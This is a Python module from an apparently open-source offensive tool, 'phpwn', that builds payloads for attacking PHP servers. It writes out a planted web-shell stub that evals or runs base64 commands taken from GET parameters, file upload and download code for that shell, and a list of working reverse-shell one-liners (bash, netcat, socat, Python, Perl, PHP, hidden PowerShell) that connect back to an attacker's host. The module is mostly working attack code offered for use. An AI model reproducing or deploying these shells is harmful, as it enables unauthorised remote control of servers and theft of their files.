# -*- coding: utf-8 -*-
#
# phpwn — payload builders: blocks, stub, shells, transfers
# © 2026 notnomoro — MIT — https://github.com/notnomoro/phpwn
#
"""Payload builders.

Everything sent inside a session file or a stub is base64, so quotes,
newlines, ``?>`` and ``|`` never break the PHP serialisation.  Two flavours:

* ``command`` — ``system(base64_decode(...))``: a real shell command.
* ``php``     — ``eval(base64_decode(...))``: pure PHP, which keeps working
  when ``disable_functions`` switches off ``system`` and friends.

The planted stub answers both hooks (``c`` and ``p``) behind a marker, and
this module also carries the reverse-shell variants and the file-transfer
blocks used by the interactive shell.
"""

from __future__ import annotations

import base64
import secrets
import shlex


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def unb64(text: str) -> str:
    return base64.b64decode(text.encode()).decode("utf-8", "replace")


def _php_quote(text: str) -> str:
    """Single-quoted PHP string literal."""
    return "'" + text.replace("\\", "\\\\").replace("'", "\\'") + "'"


def command_block(command: str, nonce: str) -> str:
    """PHP block printing markers around the base64 command."""
    return (f"echo '{nonce}_S';system(base64_decode('{b64(command)}'));"
            f"echo '{nonce}_E';")


def eval_block(code: str, nonce: str) -> str:
    """PHP block that evals *code* between markers (no system() needed)."""
    return (f"echo '{nonce}_S';eval(base64_decode('{b64(code)}'));"
            f"echo '{nonce}_E';")


def stub_code() -> str:
    """The persistent stub: one file, two hooks.

    ``m`` is the marker, ``c`` a base64 system command, ``p`` base64 PHP to
    eval.  ``p`` survives ``disable_functions``; ``c`` survives ``eval``
    hardening (Suhosin-style).  Both print between markers.
    """
    return ("<?php $m=isset($_GET['m'])?$_GET['m']:'';echo $m,'_S';"
            "if(isset($_GET['p'])){eval(base64_decode($_GET['p']));}"
            "elseif(isset($_GET['c'])){@system(base64_decode($_GET['c']));}"
            "echo $m,'_E';?>")


def stub_probe_code() -> str:
    """What the planter evals to prove the stub executes (no system call)."""
    return "echo 'ok';"


def upload_code(remote_path: str, chunk_b64: str, append: bool) -> str:
    """PHP code (eval hook) appending one base64 chunk to *remote_path*."""
    flags = "FILE_APPEND" if append else "0"
    return (f"file_put_contents({_php_quote(remote_path)},"
            f"base64_decode('{chunk_b64}'),{flags});echo 'w';")


def download_code(remote_path: str) -> str:
    """PHP code (eval hook) printing the file base64-encoded, or '' on miss."""
    return (f"$d=@file_get_contents({_php_quote(remote_path)});"
            "echo $d===false?'':base64_encode($d);")


def backgrounded(command: str, os_hint: str = "") -> str:
    """Detach a command so the PHP request returns at once (reverse shells)."""
    if os_hint == "windows":
        return f'start /b "" {command}'
    return f"nohup {command} >/dev/null 2>&1 &"


def reverse_shells(lhost: str, lport: int, os_hint: str = "") -> list:
    """(name, command) variants, best first for the guessed OS.

    The set follows the revshells.com catalogue: the usual suspects in the
    order they tend to exist on a real box, so `auto` finds a working one
    fast.  The `php` variant is almost always available here — the target
    runs PHP by definition.
    """
    fifo = f"/tmp/.phpwn_{secrets.token_hex(4)}"
    python_code = (
        "import socket,os,pty;"
        "s=socket.socket();"
        f"s.connect((\"{lhost}\",{lport}));"
        "[os.dup2(s.fileno(),fd) for fd in (0,1,2)];"
        "pty.spawn(\"/bin/sh\")")
    perl_code = (
        "use Socket;"
        f"$i=\"{lhost}\";$p={lport};"
        "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
        "if(connect(S,sockaddr_in($p,inet_aton($i)))){"
        "open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");"
        "exec(\"/bin/sh -i\");};")
    unix = [
        ("bash", f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
        ("sh", f"sh -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
        ("php", "php -r " + shlex.quote(
            f"$sock=fsockopen(\"{lhost}\",{lport});"
            "exec(\"/bin/sh -i <&3 >&3 2>&3\");")),
        ("nc-mkfifo",
         f"rm -f {fifo}; mkfifo {fifo} && cat {fifo} | sh -i 2>&1 | "
         f"nc {lhost} {lport} > {fifo}"),
        ("nc -e", f"nc -e /bin/sh {lhost} {lport}"),
        ("busybox-nc", f"busybox nc {lhost} {lport} -e /bin/sh"),
        ("socat", f"socat TCP:{lhost}:{lport} EXEC:/bin/sh"),
        ("python3", "python3 -c " + shlex.quote(python_code)),
        ("python", "python -c " + shlex.quote(python_code)),
        ("perl", "perl -e " + shlex.quote(perl_code)),
    ]
    windows = [
        ("powershell",
         "powershell -nop -w hidden -c \""
         f"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
         "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
         "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
         "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
         "$r=(iex $d 2>&1|Out-String);"
         "$r2=$r+'PS '+(pwd).Path+'> ';"
         "$y=([text.encoding]::ASCII).GetBytes($r2);"
         "$s.Write($y,0,$y.Length);$s.Flush()};$c.Close()\""),
    ]
    return (windows + unix) if os_hint == "windows" else (unix + windows)


def tty_tips() -> list:
    return [
        "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'"
        "   # o: script -qc /bin/bash /dev/null",
        "Ctrl-Z y en tu terminal:  stty raw -echo; fg   (luego: reset)",
        "export TERM=xterm SHELL=/bin/bash; stty rows 40 cols 120",
    ]
